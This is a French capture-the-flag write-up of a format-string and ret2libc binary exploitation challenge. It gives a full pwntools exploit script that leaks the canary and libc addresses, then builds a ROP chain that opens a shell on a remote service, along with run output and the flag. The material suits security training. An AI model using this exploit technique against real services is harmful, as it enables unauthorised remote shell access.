# La station du Djoliba

- Catégorie : pwn
- Points : 250
- Date : 2026-12-03

## Énoncé court

Service réseau de station hydrologique vulnérable à un format-string ; binaire + `libc.so.6` (Ubuntu 22.04) fournis.

## Chaîne complète

1. **Leak format-string direct-parameter-access** : un seul envoi `%29$p` (canary) suivi de `%8$s` (adresse GOT de `puts` passée en argument) permet de leaker à la fois le canary de la pile et l'adresse réelle de `puts` dans la libc, en une seule requête.
2. **Calcul de la base libc** à partir de l'offset connu de `puts`, puis calcul des adresses de `system`, `/bin/sh` et d'un gadget `pop rdi; ret`.
3. **ret2libc** : second envoi, débordement de pile classique (88 octets de padding + canary rejoué + 8 octets de padding de saved RBP) suivi d'une chaîne ROP `pop rdi; ret` → `/bin/sh` → `system` → `exit`, pour obtenir un shell et lire le flag.

Piège rencontré et corrigé : placer l'adresse cible (petite valeur, donc contenant un octet nul en little-endian) *avant* le `%N$s` tronque le parsing du format string au premier `\x00`. Il faut toujours mettre la directive `%N$s` en premier (dans un slot d'argument dédié, padding compris) et l'adresse cible dans le qword suivant, avec le numéro d'argument incrémenté en conséquence.

## Commandes et sorties réelles

```bash
# Récupération du bon loader pour matcher la libc fournie (Ubuntu 22.04 / glibc 2.35)
cp /home/Katagiri/ctf-dist/hard/ld-linux-x86-64.so.2 .
./ld-linux-x86-64.so.2 --library-path . ./djoliba   # repro locale fidèle au remote

$ python3 exploit_final.py 2.29.171.15 34391
[*] canary=0x... puts=0x7f...
[*] libc base = 0x7f...
[*] pop_rdi=0x... system=0x... binsh=0x...
$ cat flag*
GN{10e017cedabca2bbcb33bc5cb69d2174}
```

## Script complet

```python
from pwn import *
import re, sys
context.log_level = 'info'
context.arch = 'amd64'
libc = ELF("./libc.so.6")
HOST = sys.argv[1] if len(sys.argv)>1 else "2.29.171.15"
PORT = int(sys.argv[2]) if len(sys.argv)>2 else 34391
io = remote(HOST, PORT)
io.recvuntil(b"Identificateur de station :")
puts_got = 0x404020
payload = b"%29$pXXX" + b"%8$sAAAA" + p64(puts_got)
io.sendline(payload)
out = io.recvuntil(b"Niveau d'eau", timeout=5)
m = re.search(rb"\[(0x[0-9a-f]+)XXX(.*?)AAAA", out, re.S)
canary = int(m.group(1), 16)
leak_raw = m.group(2)
leak_bytes = leak_raw + b"\x00" * (8 - len(leak_raw))
puts_addr = u64(leak_bytes[:8])
base = puts_addr - libc.symbols['puts']
pop_rdi = base + 0x2a3e5
system_addr = base + libc.symbols['system']
binsh_addr = base + next(libc.search(b"/bin/sh\x00"))
ret_gadget = pop_rdi + 1
payload2 = b"A"*88 + p64(canary) + b"B"*8 + p64(pop_rdi) + p64(binsh_addr) + p64(ret_gadget) + p64(system_addr)
io.recvuntil(b": ")
io.send(payload2)
io.sendline(b"cat flag* 2>/dev/null; cat /flag* 2>/dev/null; find / -maxdepth 3 -iname '*flag*' 2>/dev/null")
io.interactive()
```

## Tentatives ratées

1. Payload `p64(target_addr) + b"%6$s"` échouait systématiquement : les petites adresses (0x402xxx/0x404xxx) contiennent un octet `\x00` en little-endian qui tronque le parsing du format string avant d'atteindre `%6$s`. Diagnostiqué via GDB (breakpoint sur `call printf@plt`, inspection de `$rsp`/`$rdi`).
2. ROP chain crashait sur SIGSEGV exactement à l'adresse du gadget d'alignement `ret` : le `libc.search(asm('ret'))` trouvé à l'aveugle tombait dans une zone non exécutable. Confirmé par core dump (`ulimit -c unlimited` + `gdb -batch -ex bt -ex "info registers"`, RIP == adresse du gadget). Corrigé en réutilisant `pop_rdi_addr + 1`, un octet `0xc3` connu exécutable.
3. Tests locaux faux-positifs tant que le binaire chargeait la libc système de la Kali au lieu de celle fournie — corrigé en imposant le loader Ubuntu 2.35 exact via `--library-path`.


## Leçon

Pour un format-string avec direct-parameter-access : toujours faire précéder `%N$s` d'une directive de padding dédiée, jamais une valeur binaire brute contenant potentiellement un octet nul. Et ne jamais faire confiance à un gadget `ret` trouvé par recherche de pattern sans vérifier qu'il tombe dans une section exécutable.

## Flag

```
GN{10e017cedabca2bbcb33bc5cb69d2174}
```

---

Katagiri
